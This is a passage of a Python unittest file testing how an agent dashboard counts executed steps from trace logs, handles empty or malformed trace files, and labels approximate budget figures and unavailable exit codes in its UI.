                    {"executed": None, "rationale": "autopilot intent", "ts": "t0"},
                    {"executed": True, "rationale": "n32 keep digging", "ts": "t1"},
                    {"executed": True, "rationale": "dig", "ts": "t2"},
                ],
            )
            walk = dash_state.derive_walk_consumption(trace)
        self.assertFalse(walk["lower_bound"])
        self.assertEqual(walk["consumed"], 1)

    def test_empty_missing_and_torn_traces_are_safe(self) -> None:
        with TemporaryDirectory() as tmp:
            empty = Path(tmp) / "empty.jsonl"
            empty.write_text("", encoding="utf-8")
            walk_empty = dash_state.derive_walk_consumption(empty)
            torn = Path(tmp) / "torn.jsonl"
            torn.write_text(
                json.dumps({"executed": True, "rationale": "a"}) + "\n{oops",
                encoding="utf-8",
            )
            walk_torn = dash_state.derive_walk_consumption(torn)
            walk_missing = dash_state.derive_walk_consumption(Path(tmp) / "absent.jsonl")

        self.assertTrue(walk_empty["available"])
        self.assertEqual(walk_empty["consumed"], 0)
        self.assertEqual(walk_torn["consumed"], 1)   # torn last line ignored
        self.assertFalse(walk_missing["available"])

    def test_budget_block_carries_walk_consumption(self) -> None:
        """build_state wires the derivation into agent.budget.walk."""
        with TemporaryDirectory() as tmp:
            logs = Path(tmp)
            self._write_trace(
                logs / "live_trace.jsonl",
                [
                    {"executed": True, "rationale": "stage2 enter", "ts": "t0"},
                    {"executed": True, "rationale": "one", "ts": "t1"},
                    {"executed": True, "rationale": "two", "ts": "t2"},
                ],
            )
            hud = logs / "live_hud.json"
            hud.write_text(
                json.dumps(
                    {
                        "ts": "2026-11-26T12:00:00.000000Z",
                        "stage": 2,
                        "approved": ["https://lab.example/"],
                        "step_budget": 20,
                        "walk_budget": 12,
                    }
                ),
                encoding="utf-8",
            )
            with mock.patch.object(dash_state, "collect_workers", return_value=[]):
                snap = dash_state.build_state(
                    hud_path=hud, logs_dir=logs, reports_dir=logs, include_git=False
                )
        budget = snap["agent"]["budget"]
        self.assertEqual(budget["step_budget"], 20)
        self.assertTrue(budget["consumed_is_estimate"])   # step stays approximate
        walk = budget["walk"]
        self.assertEqual(walk["consumed"], 2)
        self.assertFalse(walk["lower_bound"])
        self.assertEqual(walk["basis"], "live_trace.executed")

    def test_ui_labels_walk_exact_and_step_approx(self) -> None:
        js = (
            Path(__file__).resolve().parent / "blazar_core/dashboard/assets/app.js"
        ).read_text(encoding="utf-8")
        self.assertIn("lower bound", js)
        self.assertIn("exact", js)
        self.assertIn("lifetime commands", js)
        self.assertIn("executed:null", js)

    def test_ui_marks_exit_code_unavailable(self) -> None:
        """No exit code is invented: the panel says 'exit n/a' while it is a gap."""
        root = Path(__file__).resolve().parent
        js = (root / "blazar_core/dashboard/assets/app.js").read_text(encoding="utf-8")
        html = (root / "blazar_core/dashboard/assets/index.html").read_text(
            encoding="utf-8"
        )
        self.assertIn("exit n/a", js)
        self.assertIn('id="output-exit"', html)
        self.assertIn("output-exit", js)
        # Nothing reads an exit code off the payload — there is none to read.
        self.assertNotIn("out.returncode", js)
        self.assertNotIn("out.exit_code", js)


if __name__ == "__main__":
    unittest.main()
